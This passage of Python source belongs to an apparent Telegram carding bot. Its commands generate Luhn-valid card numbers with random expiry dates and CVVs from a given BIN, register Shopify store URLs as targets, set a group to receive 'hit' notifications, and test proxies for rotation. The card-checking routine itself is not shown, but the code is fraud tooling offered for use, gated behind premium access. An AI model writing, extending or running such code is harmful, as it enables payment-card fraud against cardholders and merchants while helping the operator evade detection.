        await event.reply(f"✅ Required group set to: {target}")

    @bot.on(events.NewMessage(pattern='/setstartimage'))
    async def set_start_image(event):
        if not is_admin(event.sender_id):
            await event.reply("Admin only")
            return
        parts = event.raw_text.split(maxsplit=1)
        if len(parts) < 2:
            await event.reply("Usage: `/setstartimage <URL>`")
            return
        url = parts[1].strip()
        config = await load_config()
        config["start_image_url"] = url
        await save_config(config)
        await event.reply(f"✅ Start image set to: {url}")

    @bot.on(events.NewMessage(pattern='/sethitgroup'))
    async def set_hit_group(event):
        if not is_admin(event.sender_id):
            await event.reply("Admin only")
            return
        parts = event.raw_text.split(maxsplit=1)
        if len(parts) < 2:
            await event.reply("Usage: `/sethitgroup -1001234567890`")
            return
        group_id = int(parts[1].strip())
        config = await load_config()
        config["hit_group_id"] = group_id
        await save_config(config)
        await event.reply(f"✅ Hit notification group set to: {group_id}")

    @bot.on(events.NewMessage(pattern='/showconfig'))
    async def show_config(event):
        if not is_admin(event.sender_id):
            await event.reply("Admin only")
            return
        config = await load_config()
        text = f"""📋 **Current Configuration**
Required Channel: `{config.get('required_channel_id')}`
Required Group: `{config.get('required_group_id')}`
Start Image URL: `{config.get('start_image_url')}`
Hit Group ID: `{config.get('hit_group_id')}`
"""
        await event.reply(premium_emoji(text), parse_mode='html')

    @bot.on(events.NewMessage(pattern='/addsite'))
    async def addsite_cmd(event):
        if not is_admin(event.sender_id):
            await event.reply(premium_emoji("Admin only"), parse_mode='html')
            return
        parts = event.raw_text.split(maxsplit=1)
        if len(parts) < 2:
            await event.reply(premium_emoji("Usage: `/addsite https://example.myshopify.com`"), parse_mode='html')
            return
        url = parts[1].strip()
        if not url.startswith('http'):
            url = 'https://' + url
        sites = load_sites()
        if url in sites:
            await event.reply(premium_emoji("Site already exists"), parse_mode='html')
            return
        with open(SITES_FILE, 'a') as f:
            f.write(url + '\n')
        await event.reply(premium_emoji(f"✅ Site added: {url}"), parse_mode='html')

    @bot.on(events.NewMessage(pattern='/gen'))
    async def gen_cmd(event):
        if not await force_join_check(event):
            return
        if not is_premium(event.sender_id):
            await event.reply(premium_emoji("Premium only"), parse_mode='html')
            return
        parts = event.raw_text.split()
        if len(parts) < 2:
            await event.reply(premium_emoji("Usage: `/gen 625814260257` (BIN)"), parse_mode='html')
            return
        bin_num = parts[1].strip()[:6]
        def luhn_checksum(card):
            def digits_of(n): return [int(d) for d in str(n)]
            digits = digits_of(card)
            odd = digits[-1::-2]
            even = digits[-2::-2]
            chk = sum(odd)
            for d in even:
                chk += sum(digits_of(d*2))
            return chk % 10
        def generate_card(bin_prefix, length=16):
            card = bin_prefix + ''.join(str(random.randint(0,9)) for _ in range(length - len(bin_prefix) - 1))
            check = (10 - luhn_checksum(card + '0')) % 10
            return card + str(check)
        card_num = generate_card(bin_num)
        mm = str(random.randint(1,12)).zfill(2)
        yy = str(random.randint(25,30))
        cvv = str(random.randint(100,999))
        generated = f"{card_num}|{mm}|{yy}|{cvv}"
        await event.reply(premium_emoji(f"🎲 **Generated Card**\n<code>{generated}</code>"), parse_mode='html')

    @bot.on(events.NewMessage(pattern='/proxy'))
    async def proxy_mgmt(event):
        if not await force_join_check(event):
            return
        if not is_premium(event.sender_id):
            await event.reply("Premium only")
            return
        proxies = load_proxies()
        if not proxies:
            await event.reply("No proxies in proxy.txt")
            return
        await event.reply(f"Testing {len(proxies)} proxies...")
        alive = []
        for p in proxies[:20]:
            try:
                async with aiohttp.ClientSession() as sess:
                    async with sess.get('http://api.ipify.org', proxy=f'http://{p}', timeout=5) as r:
                        if r.status == 200:
                            alive.append(p)
            except:
                pass
        with open(PROXY_FILE, 'w') as f:
            for a in alive:
                f.write(a+'\n')
        await event.reply(f"✅ {len(alive)} working proxies saved")

    @bot.on(events.NewMessage(pattern='/site'))
    async def site_mgmt(event):
        if not await force_join_check(event):
            return
        if not is_premium(event.sender_id):
            await event.reply("Premium only")
            return
        sites = load_sites()
        if not sites:
            await event.reply("No sites")
            return
        await event.reply(f"Total sites: {len(sites)}\nUse `/addsite` to add more")

    await bot.run_until_disconnected()

if __name__ == "__main__":
    asyncio.run(main())